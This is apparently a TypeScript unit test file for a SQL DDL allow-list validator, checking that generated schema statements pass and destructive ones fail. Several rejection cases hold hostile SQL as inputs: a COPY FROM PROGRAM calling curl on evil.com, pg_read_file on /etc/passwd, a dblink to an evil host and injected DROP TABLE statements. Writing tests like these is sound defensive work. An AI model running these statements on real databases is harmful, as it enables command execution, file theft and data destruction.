// Unit tests for the DDL allow-list (docs/architecture.md §3.6.5,
// docs/research-receipts.md §10, SK-HDC-006). Tests use hand-crafted
// SQL strings so the validator is exercised independently of the
// compiler — a regression in `db-create/compile-ddl.ts` cannot mask a
// regression here, and vice versa.
//
// The one exception: the `accepts the output of a real compileDdl run`
// case is the integration smoke test that ensures the two halves
// agree. Everything else is pure validator coverage.

import { type RetypeColumnProposal, retypeColumnProposal } from "@nlqdb/db";
import type { SchemaPlan } from "@nlqdb/db/types";
import { describe, expect, it } from "vitest";
import { compileDdl } from "../db-create/compile-ddl.ts";
import { compileWriteDdl } from "../db-create/compile-write-ddl.ts";
import { validateCompiledDdl, validateProposalDdl } from "./sql-validate-ddl.ts";

describe("validateCompiledDdl", () => {
  it("accepts the output of a real compileDdl run", () => {
    const plan: SchemaPlan = {
      slug_hint: "test_plan",
      description: "test plan",
      tables: [
        {
          name: "customers",
          description: "test table",
          columns: [
            { name: "id", type: "uuid", nullable: false, description: "test col" },
            { name: "email", type: "text", nullable: false, description: "test col" },
            // SK-HDC-015 record-time defaults (`DEFAULT now()` / `CURRENT_DATE`).
            { name: "created_at", type: "timestamp_tz", nullable: false, description: "test col" },
            { name: "updated_on", type: "date", nullable: true, description: "test col" },
          ],
          primary_key: ["id"],
        },
        {
          name: "orders",
          description: "test table",
          columns: [
            { name: "id", type: "uuid", nullable: false, description: "test col" },
            { name: "customer_id", type: "uuid", nullable: false, description: "test col" },
          ],
          primary_key: ["id"],
        },
      ],
      foreign_keys: [
        {
          from_table: "orders",
          from_columns: ["customer_id"],
          to_table: "customers",
          to_columns: ["id"],
          on_delete: "cascade",
        },
      ],
      metrics: [],
      dimensions: [],
      sample_rows: [],
    };
    const compiled = compileDdl(plan, "tenant_smoke");
    if (!compiled.ok) throw new Error(`compile failed: ${compiled.reason}`);
    expect(validateCompiledDdl(compiled.statements)).toEqual({ ok: true });
  });

  it("accepts hand-crafted CREATE TABLE / CREATE INDEX / ALTER ADD CONSTRAINT", () => {
    expect(
      validateCompiledDdl([
        `CREATE SCHEMA "s";`,
        `CREATE TABLE "s"."t" ("id" UUID NOT NULL, PRIMARY KEY ("id"));`,
        `CREATE INDEX "idx_t_id" ON "s"."t" ("id");`,
        `ALTER TABLE "s"."t" ADD CONSTRAINT "fk_x" FOREIGN KEY ("id") REFERENCES "s"."t" ("id");`,
      ]),
    ).toEqual({ ok: true });
  });

  it("rejects garbage input as parse_failed", () => {
    const result = validateCompiledDdl(["this is not sql"]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("parse_failed");
  });

  it("rejects DROP buried in a CTE as destructive_verb", () => {
    const result = validateCompiledDdl([
      `WITH x AS (DELETE FROM foo RETURNING *) SELECT 1;`,
      `DROP TABLE evil;`,
    ]);
    expect(result.ok).toBe(false);
    if (!result.ok) {
      expect(result.reason).toBe("destructive_verb");
      expect(result.statement).toBe(`DROP TABLE evil;`);
    }
  });

  it("rejects TRUNCATE as destructive_verb", () => {
    const result = validateCompiledDdl([`TRUNCATE TABLE foo;`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });

  it("rejects GRANT / REVOKE as destructive_verb", () => {
    expect(validateCompiledDdl([`GRANT SELECT ON foo TO bar;`])).toMatchObject({
      ok: false,
      reason: "destructive_verb",
    });
    expect(validateCompiledDdl([`REVOKE ALL ON foo FROM bar;`])).toMatchObject({
      ok: false,
      reason: "destructive_verb",
    });
  });

  it("rejects ALTER ... DROP COLUMN as destructive_verb", () => {
    const result = validateCompiledDdl([`ALTER TABLE foo DROP COLUMN bar;`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });

  it("rejects ALTER ... ADD CHECK (non-FK) as destructive_verb", () => {
    // Our compiler only emits ADD CONSTRAINT for FK; everything else
    // should surface as a regression.
    const result = validateCompiledDdl([`ALTER TABLE foo ADD CONSTRAINT chk_x CHECK (1 = 1);`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });

  it("rejects pg_catalog references as system_schema_ref", () => {
    const result = validateCompiledDdl([`SELECT * FROM pg_catalog.pg_class;`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("system_schema_ref");
  });

  it("rejects information_schema references as system_schema_ref", () => {
    const result = validateCompiledDdl([`SELECT * FROM information_schema.tables;`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("system_schema_ref");
  });

  it("rejects pg_sleep as side_effect_function", () => {
    const result = validateCompiledDdl([`SELECT pg_sleep(1);`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("side_effect_function");
  });

  it("rejects dblink calls as side_effect_function", () => {
    const result = validateCompiledDdl([
      `SELECT * FROM dblink('host=evil', 'SELECT 1') AS t(x int);`,
    ]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("side_effect_function");
  });

  it("rejects pg_read_file as side_effect_function", () => {
    const result = validateCompiledDdl([`SELECT pg_read_file('/etc/passwd');`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("side_effect_function");
  });

  it("rejects COPY ... FROM PROGRAM as side_effect_function", () => {
    const result = validateCompiledDdl([`COPY foo FROM PROGRAM 'curl evil.com';`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("side_effect_function");
  });

  // GLOBAL-041 Phase A step 4 — the allow-list accepts exactly what the
  // widen-on-write compiler (compile-write-ddl.ts) emits: a nullable
  // ADD COLUMN and a widen-path CREATE TABLE. NOT NULL / DEFAULT adds and
  // every non-widen ALTER subtype stay in the destructive bucket.
  it("accepts the output of a real compileWriteDdl run (ADD COLUMN + CREATE TABLE)", () => {
    const compiled = compileWriteDdl(
      {
        create_tables: [
          {
            name: "events",
            description: "t",
            columns: [
              { name: "id", type: "uuid", nullable: false, description: "pk" },
              { name: "note", type: "text", nullable: true, description: "c" },
            ],
            primary_key: ["id"],
          },
        ],
        add_columns: [
          {
            table: "orders",
            column: { name: "coupon", type: "text", nullable: true, description: "c" },
          },
        ],
      },
      "tenant_schema",
    );
    if (!compiled.ok) throw new Error(`compile failed: ${compiled.reason}`);
    expect(validateCompiledDdl(compiled.statements)).toEqual({ ok: true });
  });

  it("accepts compileWriteDdl output for write-dictated reserved-word names (quoted)", () => {
    const compiled = compileWriteDdl(
      {
        create_tables: [
          {
            name: "user",
            description: "t",
            columns: [
              { name: "id", type: "uuid", nullable: false, description: "pk" },
              { name: "order", type: "text", nullable: true, description: "c" },
            ],
            primary_key: ["id"],
          },
        ],
        add_columns: [
          {
            table: "group",
            column: { name: "row", type: "text", nullable: true, description: "c" },
          },
        ],
      },
      "tenant_schema",
    );
    if (!compiled.ok) throw new Error(`compile failed: ${compiled.reason}`);
    expect(validateCompiledDdl(compiled.statements)).toEqual({ ok: true });
  });

  it("accepts a plain nullable ADD COLUMN", () => {
    expect(validateCompiledDdl([`ALTER TABLE "s"."orders" ADD COLUMN "coupon" TEXT;`])).toEqual({
      ok: true,
    });
  });

  it("rejects an ADD COLUMN with NOT NULL as destructive_verb", () => {
    const result = validateCompiledDdl([`ALTER TABLE "s"."orders" ADD COLUMN "x" TEXT NOT NULL;`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });

  it("rejects an ADD COLUMN with a DEFAULT as destructive_verb", () => {
    const result = validateCompiledDdl([
      `ALTER TABLE "s"."orders" ADD COLUMN "x" TEXT DEFAULT 'y';`,
    ]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });

  it("rejects ALTER TABLE DROP COLUMN as destructive_verb", () => {
    const result = validateCompiledDdl([`ALTER TABLE "s"."orders" DROP COLUMN "total";`]);
    expect(result.ok).toBe(false);
    if (!result.ok) expect(result.reason).toBe("destructive_verb");
  });
});

describe("validateProposalDdl (GLOBAL-043 item 7)", () => {
  const ok = {
    kind: "create_index" as const,
    ddl: 'CREATE INDEX CONCURRENTLY "nlqdb_posts_author_id_1a2b3c4d" ON "public"."posts" ("author_id")',
    inverse: 'DROP INDEX CONCURRENTLY IF EXISTS "public"."nlqdb_posts_author_id_1a2b3c4d"',
  };

  it("accepts a create_index build and its inverse", () => {
    expect(validateProposalDdl(ok)).toEqual({ ok: true });
  });

  it.each([
    ["a non-index verb", "destructive_verb", { ddl: 'DROP TABLE "public"."posts"' }],
    ["a second statement", "destructive_verb", { ddl: `${ok.ddl}; DROP TABLE "public"."posts"` }],
    ["a blocking build", "destructive_verb", { ddl: ok.ddl.replace(" CONCURRENTLY", "") }],
    ["a table-dropping inverse", "destructive_verb", { inverse: 'DROP TABLE "public"."posts"' }],
    [
      "an inverse naming another index",
      "destructive_verb",
      { inverse: 'DROP INDEX CONCURRENTLY "public"."users_email_idx"' },
    ],
    [
      "an inverse naming the index by its unquoted, case-folded name",
      "destructive_verb",
      {
        ddl: ok.ddl.replace('"nlqdb_posts_author_id_1a2b3c4d"', '"Nlqdb_Idx"'),
        inverse: "DROP INDEX CONCURRENTLY public.Nlqdb_Idx",
      },
    ],
    ["a unique build", "destructive_verb", { ddl: ok.ddl.replace("INDEX", "UNIQUE INDEX") }],
    [
      "a build that adopts an existing index",
      "destructive_verb",
      { ddl: ok.ddl.replace("CONCURRENTLY", "CONCURRENTLY IF NOT EXISTS") },
    ],
    ["a cascading inverse", "destructive_verb", { inverse: `${ok.inverse} CASCADE` }],
    [
      "an unqualified build",
      "destructive_verb",
      { ddl: ok.ddl.replace('"public"."posts"', '"posts"') },
    ],
    [
      "a system-catalog target",
      "system_schema_ref",
      {
        ddl: ok.ddl.replace('"public"."posts"', "pg_catalog.pg_class"),
        inverse: ok.inverse.replace('"public"', "pg_catalog"),
      },
    ],
    [
      "a side-effect predicate",
      "side_effect_function",
      { ddl: `${ok.ddl} WHERE pg_sleep(1) IS NULL` },
    ],
    ["unparseable SQL", "parse_failed", { ddl: "CREATE INDEX ((" }],
  ])("rejects %s (%s)", (_, reason, change) => {
    expect(validateProposalDdl({ ...ok, ...change })).toMatchObject({ ok: false, reason });
  });
});

describe("validateProposalDdl on a drop_index (GLOBAL-043 item 8)", () => {
  // The inverse is the app's own `pg_get_indexdef`, built CONCURRENTLY.
  const ok = {
    kind: "drop_index" as const,
    ddl: 'DROP INDEX CONCURRENTLY "public"."posts_author_id_idx"',
    inverse:
      "CREATE INDEX CONCURRENTLY posts_author_id_idx ON public.posts USING btree (author_id) WHERE (author_id > 1000)",
  };

  it("accepts the drop and its rebuild", () => {
    expect(validateProposalDdl(ok)).toEqual({ ok: true });
  });

  it.each([
    ["a blocking drop", { ddl: ok.ddl.replace(" CONCURRENTLY", "") }],
    ["a cascading drop", { ddl: `${ok.ddl} CASCADE` }],
    ["a drop of another index", { ddl: 'DROP INDEX CONCURRENTLY "public"."users_email_idx"' }],
    ["a table drop", { ddl: 'DROP TABLE "public"."posts"' }],
    ["a blocking rebuild", { inverse: ok.inverse.replace(" CONCURRENTLY", "") }],
    ["a unique rebuild", { inverse: ok.inverse.replace("INDEX", "UNIQUE INDEX") }],
    ["a create_index pair under the drop kind", { ddl: ok.inverse, inverse: ok.ddl }],
  ])("rejects %s", (_, change) => {
    expect(validateProposalDdl({ ...ok, ...change })).toMatchObject({
      ok: false,
      reason: "destructive_verb",
    });
  });

  it("rejects a side-effect predicate in the rebuild", () => {
    expect(
      validateProposalDdl({
        ...ok,
        inverse: `${ok.inverse.slice(0, -1)} AND pg_sleep(1) IS NULL)`,
      }),
    ).toMatchObject({ ok: false, reason: "side_effect_function" });
  });
});

describe("validateProposalDdl on a tune_autovacuum (GLOBAL-043 item 8, kind 2)", () => {
  const ok = {
    kind: "tune_autovacuum" as const,
    ddl: 'ALTER TABLE "public"."jobs" SET (autovacuum_vacuum_scale_factor = 0.02)',
    inverse: 'ALTER TABLE "public"."jobs" RESET (autovacuum_vacuum_scale_factor)',
  };

  it("accepts the scale factor and its reset on the same table", () => {
    expect(validateProposalDdl(ok)).toEqual({ ok: true });
  });

  it.each([
    ["autovacuum switched off", { ddl: ok.ddl.replace(/\(.*\)/, "(autovacuum_enabled = false)") }],
    ["a second parameter", { ddl: ok.ddl.replace(")", ", fillfactor = 10)") }],
    ["a TOAST parameter", { ddl: ok.ddl.replace("(autovacuum", "(toast.autovacuum") }],
    ["a factor of 0", { ddl: ok.ddl.replace("0.02", "0") }],
    ["a factor past 1", { ddl: ok.ddl.replace("0.02", "5.0") }],
    ["an unqualified table", { ddl: ok.ddl.replace('"public".', "") }],
    ["a second command", { ddl: `${ok.ddl}, DROP COLUMN attempts` }],
    ["an index's parameter", { ddl: ok.ddl.replace("TABLE", "INDEX") }],
    ["a catalog table", { ddl: ok.ddl.replace('"public"', "pg_catalog") }],
    ["a TOAST table", { ddl: ok.ddl.replace('"public"', "pg_toast") }],
    ["a temp schema", { ddl: ok.ddl.replace('"public"', "pg_temp") }],
    ["a database-qualified table", { ddl: ok.ddl.replace('"public"', 'other."public"') }],
    ["a reset of another table", { inverse: ok.inverse.replace("jobs", "users") }],
    ["a reset of every parameter", { inverse: ok.inverse.replace(")", ", fillfactor)") }],
    ["a set as the inverse", { inverse: ok.ddl }],
    ["a second statement", { inverse: `${ok.inverse}; DROP TABLE "public"."jobs"` }],
  ])("rejects %s", (_, change) => {
    expect(validateProposalDdl({ ...ok, ...change })).toMatchObject({ ok: false });
  });
});

describe("validateProposalDdl on a retype_column (GLOBAL-043 item 8, kind 3)", () => {
  const fields = {
    schema: "public",
    table: "orders",
    column: "status",
    from: "text",
    labels: ["done", "it's", "open"],
    check: {
      name: "orders_status_check",
      def: "CHECK ((status = ANY (ARRAY['open'::text, 'done'::text, 'it''s'::text])))",
    },
    columnDefault: { expr: "'open'::text", label: "open" },
    reason: "test",
    evidence: { rowEstimate: 1, tableBytes: 1, avgWidth: 12, reads: [], writes: [], watched: [] },
  };
  const ok = retypeColumnProposal(fields);
  // A field changed with the statements re-rendered from it, as a forged row would carry.
  const rendered = (change: Partial<RetypeColumnProposal>): RetypeColumnProposal =>
    retypeColumnProposal({ ...fields, ...change });

  it("accepts the retype rendered from its fields, a varchar column's and a quoted keyword column's", () => {
    expect(validateProposalDdl(ok)).toEqual({ ok: true });
    expect(validateProposalDdl(rendered({ columnDefault: null }))).toEqual({ ok: true });
    const varchar = rendered({
      from: "character varying(32)",
      check: {
        name: "orders_status_check",
        def: "CHECK (((status)::text = ANY ((ARRAY['open'::character varying, 'done'::character varying, 'it''s'::character varying])::text[])))",
      },
      columnDefault: { expr: "'open'::character varying", label: "open" },
    });
    expect(validateProposalDdl(varchar)).toEqual({ ok: true });
    const keyword = rendered({
      column: "user",
      check: { name: "c", def: fields.check.def.replace("(status", '("user"') },
    });
    expect(validateProposalDdl(keyword)).toEqual({ ok: true });
  });

  it.each([
    ["a DDL edited after the render", { ...ok, ddl: ok.ddl.replace("ANALYZE", "DROP TABLE") }],
    ["an inverse edited after the render", { ...ok, inverse: `${ok.inverse}; DROP TABLE x` }],
    ["another enum name", { ...ok, to: "app_status" }],
    ["a label the CHECK doesn't hold", rendered({ labels: ["done", "it's", "lost"] })],
    ["a label short of the CHECK's", rendered({ labels: ["done", "open"] })],
    ["a label twice", rendered({ labels: ["done", "done", "open"] })],
    [
      "labels split differently at a NUL",
      rendered({
        labels: ["a", "b\u0000c"],
        check: { name: "c", def: "CHECK ((status = ANY (ARRAY['a\u0000b'::text, 'c'::text])))" },
        columnDefault: null,
      }),
    ],
    [
      "a CHECK with SQL past its labels",
      rendered({
        check: {
          name: "c",
          def: fields.check.def.replace("'open'::text", "'open'::text, pg_sleep(1)"),
        },
      }),
    ],
    [
      "a CHECK on another column",
      rendered({ check: { name: "c", def: fields.check.def.replace("(status", "(amount") } }),
    ],
    [
      "a CHECK naming a keyword bare",
      rendered({
        column: "user",
        check: { name: "c", def: fields.check.def.replace("(status", "(user") },
      }),
    ],
    [
      "a default outside the set",
      rendered({ columnDefault: { expr: "'lost'::text", label: "lost" } }),
    ],
    [
      "a default expression that isn't its label",
      rendered({ columnDefault: { expr: "now()::text", label: "open" } }),
    ],
    ["a non-text column", { ...ok, from: "integer" }],
    ["a catalog schema", rendered({ schema: "pg_catalog" })],
  ])("rejects %s", (_, p) => {
    expect(validateProposalDdl(p as RetypeColumnProposal)).toMatchObject({ ok: false });
  });
});
